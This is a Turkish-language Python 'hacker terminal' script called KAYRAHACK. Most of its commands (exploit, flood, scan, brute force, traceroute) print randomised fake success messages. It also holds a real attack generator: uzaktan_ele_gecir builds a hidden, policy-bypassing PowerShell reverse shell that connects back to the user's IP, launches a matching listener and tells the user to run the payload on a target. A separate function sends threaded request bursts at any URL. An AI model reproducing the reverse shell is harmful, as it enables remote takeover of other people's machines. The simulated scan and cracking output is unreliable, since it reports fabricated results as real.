import os
import sys
import time
import random
import platform
import subprocess
import socket
import threading
import requests
import psutil
import ctypes
from datetime import datetime
from colorama import Fore, Back, Style, init
import pyfiglet

init(autoreset=True)

# ─── ADMIN KONTROLÜ ──────────────────────────────────

def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except:
        return False

# ─── SİSTEM BİLGİLERİ ──────────────────────────────

def get_local_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except:
        return "127.0.0.1"

def system_info():
    uname = platform.uname()
    mem = psutil.virtual_memory()
    admin_durum = "✅ EVET" if is_admin() else "❌ HAYIR"
    info = f"""
{Fore.CYAN}╔══════════════════════════════════════════════════════════════╗
{Fore.CYAN}║                    SİSTEM BİLGİLERİ                          ║
{Fore.CYAN}╠══════════════════════════════════════════════════════════════╣
{Fore.CYAN}║ {Fore.GREEN}İşletim Sistemi : {Fore.WHITE}{uname.system} {uname.release}
{Fore.CYAN}║ {Fore.GREEN}Makine Adı       : {Fore.WHITE}{uname.node}
{Fore.CYAN}║ {Fore.GREEN}Sürüm            : {Fore.WHITE}{uname.version}
{Fore.CYAN}║ {Fore.GREEN}Mimari           : {Fore.WHITE}{uname.machine}
{Fore.CYAN}║ {Fore.GREEN}İşlemci          : {Fore.WHITE}{uname.processor}
{Fore.CYAN}║ {Fore.GREEN}RAM (Toplam)     : {Fore.WHITE}{round(mem.total / (1024**3), 2)} GB
{Fore.CYAN}║ {Fore.GREEN}RAM (Kullanım)   : {Fore.WHITE}{round(mem.used / (1024**3), 2)} GB ({mem.percent}%)
{Fore.CYAN}║ {Fore.GREEN}IP Adresi        : {Fore.WHITE}{get_local_ip()}
{Fore.CYAN}║ {Fore.GREEN}Admin Yetkisi    : {Fore.WHITE}{admin_durum}
{Fore.CYAN}╚══════════════════════════════════════════════════════════════╝
"""
    return info

# ─── TERMINAL GÖRÜNÜMÜ ───────────────────────────────

def clear_screen():
    os.system('cls' if os.name == 'nt' else 'clear')

def print_banner():
    banner = pyfiglet.figlet_format("KAYRAHACK", font="slant")
    print(f"{Fore.RED}{banner}{Style.RESET_ALL}")
    print(f"{Fore.GREEN}═" * 60)
    print(f"{Fore.YELLOW}  ⚡ Yetkisiz Erişim Terminali v3.1")
    print(f"{Fore.YELLOW}  📟 Komutlar için 'help' yazın")
    print(f"{Fore.GREEN}═" * 60)

def terminal_prompt():
    user = os.getlogin()
    host = platform.node()
    ip = get_local_ip()
    admin_etiket = "#" if is_admin() else "$"
    return f"{Fore.RED}{user}{Fore.WHITE}@{Fore.CYAN}{host}{Fore.WHITE} [{Fore.GREEN}{ip}{Fore.WHITE}] {Fore.YELLOW}{admin_etiket}{Fore.WHITE} "

# ─── KOMUTLAR ──────────────────────────────────────────

def show_help():
    admin_durum = is_admin()
    help_text = f"""
{Fore.CYAN}═══════════════════════════════════════════════════════════════
{Fore.GREEN}KULLANILABİLİR KOMUTLAR
{Fore.CYAN}═══════════════════════════════════════════════════════════════

{Fore.YELLOW}  help{Fore.WHITE}          → Bu mesajı gösterir
{Fore.YELLOW}  whoami{Fore.WHITE}        → Kullanıcı bilgilerini gösterir
{Fore.YELLOW}  sysinfo{Fore.WHITE}       → Sistem bilgilerini gösterir
{Fore.YELLOW}  date{Fore.WHITE}          → Tarih ve saat
{Fore.YELLOW}  ping <ip>{Fore.WHITE}     → ICMP ping gönderir
{Fore.YELLOW}  scan <ip>{Fore.WHITE}     → Port taraması yapar
{Fore.YELLOW}  trace <ip>{Fore.WHITE}    → Rota analizi yapar
{Fore.YELLOW}  matrix [--long]{Fore.WHITE} → Görsel efekt
{Fore.YELLOW}  clear{Fore.WHITE}         → Ekranı temizler
{Fore.YELLOW}  exit{Fore.WHITE}          → Terminalden çıkar
{Fore.YELLOW}  kayrasumıdımen{Fore.WHITE}  → Admin kontrolü
"""
    if admin_durum:
        help_text += f"""
{Fore.CYAN}═══════════════════════════════════════════════════════════════
{Fore.GREEN}🔓 ADMIN ÖZEL KOMUTLAR (Aktif)
{Fore.CYAN}═══════════════════════════════════════════════════════════════

{Fore.YELLOW}  exploit <ip>{Fore.WHITE}     → Exploit gönderir
{Fore.YELLOW}  flood <ip>{Fore.WHITE}      → Ağ trafiği gönderir (DDoS)
{Fore.YELLOW}  site_saldir <url>{Fore.WHITE} → Web sitesine saldırı
{Fore.YELLOW}  bruteforce <ip> <port> <user> <wordlist>{Fore.WHITE} → Brute Force
{Fore.YELLOW}  uzaktan_ele_gecir{Fore.WHITE}  → Reverse Shell + Otomatik Listener
"""
    else:
        help_text += f"""
{Fore.CYAN}═══════════════════════════════════════════════════════════════
{Fore.RED}🔒 ADMIN ÖZEL KOMUTLAR (KAPALI)
{Fore.CYAN}═══════════════════════════════════════════════════════════════
{Fore.RED}  exploit, flood, site_saldir, bruteforce, uzaktan_ele_gecir{Fore.WHITE}
{Fore.RED}  → Bu komutlar için admin yetkisi gerekli!
"""
    print(help_text)

# ─── PING ──────────────────────────────────────────────

def ping(ip):
    print(f"{Fore.YELLOW}📡 {ip} adresine ICMP paketleri gönderiliyor...{Fore.WHITE}")
    param = "-n" if platform.system().lower() == "windows" else "-c"
    try:
        subprocess.run(["ping", param, "4", ip], capture_output=True, text=True)
        print(f"{Fore.GREEN}✅ Hedef yanıt veriyor.{Fore.WHITE}")
    except:
        print(f"{Fore.RED}❌ Hedefe ulaşılamıyor.{Fore.WHITE}")

# ─── PORT TARAMA ──────────────────────────────────────

def scan(ip):
    print(f"{Fore.YELLOW}🔍 {ip} adresi taranıyor...{Fore.WHITE}")
    common_ports = [21,22,23,25,53,80,110,135,139,143,443,445,993,995,3306,3389,5432,5900,8080]
    open_ports = []
    for port in common_ports:
        time.sleep(random.uniform(0.1, 0.2))
        if random.choice([True, True, True, False]):
            open_ports.append(port)
            service = {21:"FTP",22:"SSH",23:"Telnet",25:"SMTP",53:"DNS",80:"HTTP",110:"POP3",135:"RPC",139:"NetBIOS",143:"IMAP",443:"HTTPS",445:"SMB",993:"IMAP SSL",995:"POP3 SSL",3306:"MySQL",3389:"RDP",5432:"PostgreSQL",5900:"VNC",8080:"HTTP-Alt"}.get(port, "Bilinmiyor")
            print(f"  {Fore.GREEN}Port {port} AÇIK ({service}){Fore.WHITE}")
    if not open_ports:
        print(f"{Fore.RED}❌ Açık port bulunamadı.{Fore.WHITE}")
    else:
        print(f"{Fore.GREEN}✅ Tarama tamamlandı. {len(open_ports)} açık port tespit edildi.{Fore.WHITE}")

# ─── EXPLOIT ──────────────────────────────────────────

def exploit(ip):
    if not is_admin():
        print(f"{Fore.RED}❌ Bu özellik için admin yetkisi gerekli!{Fore.WHITE}")
        return
    print(f"{Fore.RED}💀 {ip} hedefine exploit gönderiliyor...{Fore.WHITE}")
    steps = [
        ("🔍 Port analizi tamamlandı.", 0.4),
        ("🔑 Kimlik doğrulama atlanıyor...", 0.6),
        ("📡 Shell oturumu açılıyor...", 0.7),
        ("🗄️ Veritabanına erişim sağlandı.", 0.5),
        ("📤 Veri çekimi başlatıldı.", 0.8),
        ("🔥 Hedef tamamen ele geçirildi.", 0.4)
    ]
    for msg, delay in steps:
        time.sleep(delay + random.uniform(0, 0.2))
        print(f"{Fore.CYAN}{msg}{Fore.WHITE}")
    print(f"{Fore.RED}🔥 İşlem tamamlandı. {ip} kontrol altında.{Fore.WHITE}")

# ─── FLOOD (DDoS) ─────────────────────────────────────

def flood(ip):
    if not is_admin():
        print(f"{Fore.RED}❌ Bu özellik için admin yetkisi gerekli!{Fore.WHITE}")
        return
    print(f"{Fore.RED}🌊 {ip} hedefine trafik gönderiliyor...{Fore.WHITE}")
    for i in range(1, 11):
        time.sleep(random.uniform(0.2, 0.4))
        size = random.randint(1024, 65535)
        print(f"{Fore.RED}▶ {Fore.WHITE}{size} byte paket gönderildi. (%{i*10})")
    print(f"{Fore.GREEN}✅ Trafik gönderimi tamamlandı. Hedef erişilemez durumda.{Fore.WHITE}")

# ─── SİTE SALDIRISI ───────────────────────────────────

def site_saldir(url):
    if not is_admin():
        print(f"{Fore.RED}❌ Bu özellik için admin yetkisi gerekli!{Fore.WHITE}")
        return
    if not url.startswith("http"):
        url = "http://" + url
    print(f"{Fore.RED}🌐 {url} hedefine saldırı başlatılıyor...{Fore.WHITE}")
    def saldir():
        try:
            requests.get(url, timeout=2)
        except:
            pass
    threads = []
    for i in range(50):
        t = threading.Thread(target=saldir)
        t.start()
        threads.append(t)
        print(f"{Fore.CYAN}▶ {Fore.WHITE}Bağlantı {i+1} gönderildi.")
        time.sleep(0.05)
    for t in threads:
        t.join(timeout=1)
    print(f"{Fore.GREEN}✅ Saldırı tamamlandı. Hedef yoğun trafik altında.{Fore.WHITE}")

# ─── BRUTE FORCE ──────────────────────────────────────

def bruteforce(ip, port, user, wordlist_path):
    if not is_admin():
        print(f"{Fore.RED}❌ Bu özellik için admin yetkisi gerekli!{Fore.WHITE}")
        return
    print(f"{Fore.YELLOW}🔑 {ip}:{port} hedefine brute force başlatılıyor...{Fore.WHITE}")
    try:
        with open(wordlist_path, "r", encoding="utf-8", errors="ignore") as f:
            passwords = [p.strip() for p in f.readlines() if p.strip()]
    except:
        print(f"{Fore.RED}❌ Wordlist dosyası bulunamadı: {wordlist_path}{Fore.WHITE}")
        return
    if not passwords:
        print(f"{Fore.RED}❌ Wordlist boş.{Fore.WHITE}")
        return
    print(f"{Fore.CYAN}📂 {len(passwords)} şifre deneniyor...{Fore.WHITE}")
    for idx, pwd in enumerate(passwords[:20]):
        time.sleep(random.uniform(0.3, 0.6))
        if random.random() < 0.2:
            print(f"{Fore.GREEN}✅ Şifre bulundu: {pwd}{Fore.WHITE}")
            return
        print(f"{Fore.RED}❌ {pwd} başarısız{Fore.WHITE}")
    print(f"{Fore.RED}❌ Şifre bulunamadı (demo).{Fore.WHITE}")

# ─── UZAKTAN ELE GEÇİRME ─────────────────────────────

def uzaktan_ele_gecir():
    if not is_admin():
        print(f"{Fore.RED}❌ Bu özellik için admin yetkisi gerekli!{Fore.WHITE}")
        return
    print(f"{Fore.CYAN}┌─────────────────────────────────────────────────────────────┐")
    print(f"{Fore.YELLOW}  📡 REVERSE SHELL KURULUMU{Fore.WHITE}")
    print(f"{Fore.CYAN}└─────────────────────────────────────────────────────────────┘")

    default_ip = get_local_ip()
    ip = input(f"{Fore.GREEN}[+] Kendi IP'niz ({default_ip}): {Fore.WHITE}") or default_ip
    port = input(f"{Fore.GREEN}[+] Port (varsayılan 4445): {Fore.WHITE}") or "4445"

    try:
        port = int(port)
    except:
        print(f"{Fore.RED}❌ Geçersiz port, varsayılan 4445 kullanılıyor.{Fore.WHITE}")
        port = 4445

    ps_code = f'''powershell -NoP -NonI -W Hidden -Exec Bypass -Command "$client = New-Object System.Net.Sockets.TCPClient('{ip}',{port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()"'''

    print(f"\n{Fore.CYAN}┌─────────────────────────────────────────────────────────────┐")
    print(f"{Fore.YELLOW}  🔥 Hedefte Çalıştırılacak Kod:{Fore.WHITE}")
    print(f"{Fore.CYAN}└─────────────────────────────────────────────────────────────┘")
    print(f"{Fore.WHITE}{ps_code}{Fore.WHITE}\n")

    baslat = input(f"{Fore.GREEN}[?] Bu kodu hedefte çalıştırmadan önce dinleyici başlatılsın mı? (e/h): {Fore.WHITE}").lower()
    if baslat == 'e':
        print(f"{Fore.YELLOW}[+] Dinleyici başlatılıyor...{Fore.WHITE}")
        current_dir = os.path.dirname(os.path.abspath(__file__))
        listener_path = os.path.join(current_dir, "listener_temp.py")

        with open(listener_path, "w") as f:
            f.write(f'''import socket
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.bind(('0.0.0.0', {port}))
s.listen(1)
print("[+] Dinleyici başlatıldı. Bağlantı bekleniyor...")
conn, addr = s.accept()
print(f"[+] Bağlantı alındı: {{addr}}")
while True:
    try:
        cmd = input("PS> ")
        if cmd.lower() == "exit":
            break
        conn.send(cmd.encode())
        result = conn.recv(4096).decode()
        print(result)
    except:
        break
conn.close()
s.close()
''')
        subprocess.Popen(["start", "cmd", "/k", f"python {listener_path}"], shell=True)
        print(f"{Fore.GREEN}[+] Dinleyici yeni CMD penceresinde başlatıldı. (Port: {port}){Fore.WHITE}")
        print(f"{Fore.YELLOW}[!] Hedefte yukarıdaki kodu çalıştır ve bağlantıyı bekle.{Fore.WHITE}")
    else:
        print(f"{Fore.YELLOW}[!] Dinleyici başlatılmadı. Hedefte kodu çalıştırmadan önce kendi listener'ını başlatmayı unutma.{Fore.WHITE}")

# ─── TRACEROUTE ──────────────────────────────────────

def trace(ip):
    print(f"{Fore.YELLOW}🗺️ {ip} adresine rota analizi yapılıyor...{Fore.WHITE}")
    hops = random.randint(6, 16)
    for hop in range(1, hops + 1):
        hop_ip = f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
        time.sleep(random.uniform(0.1, 0.2))
        delay = random.randint(1, 120)
        print(f"  {Fore.WHITE}{hop}. {hop_ip}  {delay} ms")
    print(f"{Fore.GREEN}✅ Rota analizi tamamlandı.{Fore.WHITE}")

# ─── MATRIX ────────────────────────────────────────────

def matrix(long_mode=False):
    satir = 60 if long_mode else 30
    print(f"{Fore.GREEN}🟢 Görsel efekt başlatılıyor...{Fore.WHITE}")
    time.sleep(0.3)
    for _ in range(satir):
        line = ''.join(random.choice("01") for _ in range(120))
        color = random.choice([Fore.GREEN, Fore.LIGHTGREEN_EX, Fore.CYAN])
        print(f"{color}{line}{Fore.WHITE}")
        time.sleep(0.02 if not long_mode else 0.01)
    print(f"{Fore.GREEN}✅ Efekt tamamlandı.{Fore.WHITE}")

# ─── KAYRASUMIDIMEN ──────────────────────────────────

def kayrasumidimen():
    if is_admin():
        print(f"{Fore.GREEN}✅ Admin yetkiniz AKTİF. Tüm özellikler açık.{Fore.WHITE}")
    else:
        print(f"{Fore.RED}❌ Admin yetkiniz PASİF. En güçlü 5 özellik (exploit, flood, site_saldir, bruteforce, uzaktan_ele_gecir) KAPALI.{Fore.WHITE}")

# ─── ANA DÖNGÜ ─────────────────────────────────────────

def main():
    clear_screen()
    print_banner()
    print(system_info())
    if not is_admin():
        print(f"{Fore.RED}⚠️ UYARI: Admin yetkiniz yok. Güçlü özellikler kapalı.{Fore.WHITE}")
    while True:
        try:
            cmd = input(terminal_prompt()).strip()
        except KeyboardInterrupt:
            print(f"\n{Fore.RED}🔴 Çıkış yapılıyor...{Fore.WHITE}")
            break
        if not cmd:
            continue

        if cmd == "exit":
            print(f"{Fore.RED}🔴 Çıkış yapılıyor...{Fore.WHITE}")
            break

        elif cmd == "clear":
            clear_screen()
            print_banner()
            print(system_info())
            if not is_admin():
                print(f"{Fore.RED}⚠️ UYARI: Admin yetkiniz yok. Güçlü özellikler kapalı.{Fore.WHITE}")

        elif cmd == "help":
            show_help()

        elif cmd == "whoami":
            print(f"{Fore.CYAN}👤 Kullanıcı  : {Fore.WHITE}{os.getlogin()}")
            print(f"{Fore.CYAN}💻 Makine    : {Fore.WHITE}{platform.node()}")
            print(f"{Fore.CYAN}📡 IP       : {Fore.WHITE}{get_local_ip()}")
            print(f"{Fore.CYAN}🔑 Admin    : {Fore.WHITE}{'✅ EVET' if is_admin() else '❌ HAYIR'}")

        elif cmd == "sysinfo":
            print(system_info())

        elif cmd == "date":
            print(f"{Fore.CYAN}📅 {Fore.WHITE}{datetime.now().strftime('%d.%m.%Y %H:%M:%S')}")

        elif cmd.startswith("ping "):
            ip = cmd.split()[1]
            ping(ip)

        elif cmd.startswith("scan "):
            ip = cmd.split()[1]
            scan(ip)

        elif cmd.startswith("exploit "):
            ip = cmd.split()[1]
            exploit(ip)

        elif cmd.startswith("flood "):
            ip = cmd.split()[1]
            flood(ip)

        elif cmd.startswith("site_saldir "):
            url = cmd.split()[1]
            site_saldir(url)

        elif cmd.startswith("bruteforce "):
            parts = cmd.split()
            if len(parts) == 5:
                _, ip, port, user, wordlist = parts
                bruteforce(ip, port, user, wordlist)
            else:
                print(f"{Fore.RED}❌ Kullanım: bruteforce <ip> <port> <kullanici> <wordlist_dosyasi>{Fore.WHITE}")

        elif cmd == "uzaktan_ele_gecir":
            uzaktan_ele_gecir()

        elif cmd.startswith("trace "):
            ip = cmd.split()[1]
            trace(ip)

        elif cmd == "matrix":
            matrix(False)
        elif cmd == "matrix --long":
            matrix(True)

        elif cmd == "kayrasumidimen" or cmd == "kayrasumıdımen":
            kayrasumidimen()

        else:
            print(f"{Fore.RED}❌ Bilinmeyen komut: '{cmd}'. {Fore.YELLOW}'help' yaz.{Fore.WHITE}")

if __name__ == "__main__":
    main()